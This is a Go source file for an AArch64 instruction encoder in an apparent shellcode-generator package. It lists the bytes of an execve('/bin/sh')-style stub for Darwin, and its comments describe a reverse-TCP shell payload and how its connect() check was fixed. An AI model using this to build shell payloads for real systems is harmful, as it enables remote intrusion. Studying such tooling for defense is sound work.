package scgen

// Minimal AArch64 instruction encoder.
//
// COMPUTED, NOT PASTED. The alternative was a blob of magic bytes with a comment
// claiming what it does; this derives each encoding from the ARM ARM field
// layout, and every function below was checked against the bytes Apple's own
// assembler produces for the same mnemonic:
//
//	adr  x0, +0x34          100001a0
//	sub  sp, sp, #0x20      d10083ff
//	stp  x0, x3, [sp]       a9000fe0
//	stp  x4, xzr, [sp,#16]  a9017fe4
//	mov  x1, sp             910003e1
//	mov  x2, #0             d2800002
//	mov  x16, #59           d2800770
//	svc  #0x80              d4001001
//
// Those eight are asserted as known-answer tests in arm64_test.go, so a wrong
// bit here fails the build rather than producing a payload that crashes on a
// target nobody can debug.
//
// Only the instructions the payloads need are here. An encoder that covered the
// whole ISA would be mostly untested code pretending to be a library.

// Register numbers. XZR and SP share encoding 31; which one it means depends on
// the instruction, which is why both names exist.
const (
	regXZR = 31
	regSP  = 31
)

// adr encodes ADR Xd, <label>, where off is the distance IN BYTES from this
// instruction's own address to the label.
//
// PC-RELATIVE, which is the whole reason the payloads are position-independent:
// no absolute address and no relocation, so the bytes work wherever they land.
// The immediate is split: the low two bits sit at 30:29 and the remaining 19 at
// 23:5 — a layout that is easy to get wrong and the KAT catches.
func adr(rd int, off int32) uint32 {
	immlo := uint32(off) & 3
	immhi := (uint32(off) >> 2) & 0x7FFFF
	return immlo<<29 | 0x10<<24 | immhi<<5 | uint32(rd)
}

// subSPImm encodes SUB SP, SP, #imm (64-bit, no shift).
func subSPImm(imm uint32) uint32 {
	return 0xD1000000 | (imm&0xFFF)<<10 | regSP<<5 | regSP
}

// stpSP encodes STP Xt, Xt2, [SP, #off]. off is in bytes and must be a multiple
// of 8: the field is a scaled 7-bit immediate, so an unscaled value would encode
// a different offset entirely rather than failing.
func stpSP(rt, rt2 int, off int) uint32 {
	imm7 := uint32(off/8) & 0x7F
	return 0xA9000000 | imm7<<15 | uint32(rt2)<<10 | regSP<<5 | uint32(rt)
}

// movFromSP encodes MOV Xd, SP, which is ADD Xd, SP, #0.
func movFromSP(rd int) uint32 {
	return 0x91000000 | regSP<<5 | uint32(rd)
}

// movzImm encodes MOVZ Xd, #imm16 — a zeroing move, so the register is fully
// defined afterwards and nothing leaks in from whatever ran before the payload.
func movzImm(rd int, imm uint16) uint32 {
	return 0xD2800000 | uint32(imm)<<5 | uint32(rd)
}

// movRegReg is MOV Xd, Xm — which AArch64 does not have as its own
// instruction. It is an alias for ORR Xd, XZR, Xm, and that is worth stating
// rather than hiding: a disassembler will show "mov", an assembler will accept
// "mov", and the encoded bits say ORR with the zero register.
//
// Needed because a syscall clobbers x0, so a file descriptor returned by
// socket() has to be parked somewhere before connect() overwrites it.
func movRegReg(rd, rm int) uint32 {
	// ORR (shifted register), 64-bit: sf=1 opc=01 01010 shift=00 N=0
	// 1010 1010 000m mmmm 0000 0011 111d dddd  (Rn = 31 = XZR)
	return 0xAA0003E0 | uint32(rm&31)<<16 | uint32(rd&31)
}

// cbnzX is CBNZ Xt, <label> — branch if the 64-bit register is not zero.
//
// off is a BYTE displacement from the CBNZ itself and must be a multiple of 4;
// the instruction encodes it divided by 4 in a signed 19-bit field.
//
// NEEDED BECAUSE A SYSCALL'S RETURN VALUE HAS TO BE CHECKED. Measured, not
// assumed: the first reverse-TCP stub ignored connect()'s result, dup2'd onto a
// failed descriptor and exec'd /bin/sh anyway — so with no listener it still
// spawned a shell (the loud part) on a dead socket (no benefit), and exited 0.
// A test with no listener caught it.
func cbnzX(rt int, off int32) uint32 {
	// sf=1 op=1: 1011 0101 iiii iiii iiii iiii iiit tttt
	imm19 := (off / 4) & 0x7FFFF
	return 0xB5000000 | uint32(imm19)<<5 | uint32(rt&31)
}

// svcImm encodes SVC #imm16, the supervisor call. Darwin uses #0x80.
func svcImm(imm uint16) uint32 {
	return 0xD4000001 | uint32(imm)<<5
}

// emit appends instructions little-endian, which is the byte order AArch64
// actually executes — the hex in a disassembler listing reads the other way
// round and has misled every person who has ever hand-checked a stub.
func emit(dst []byte, ins ...uint32) []byte {
	for _, i := range ins {
		dst = append(dst, byte(i), byte(i>>8), byte(i>>16), byte(i>>24))
	}
	return dst
}
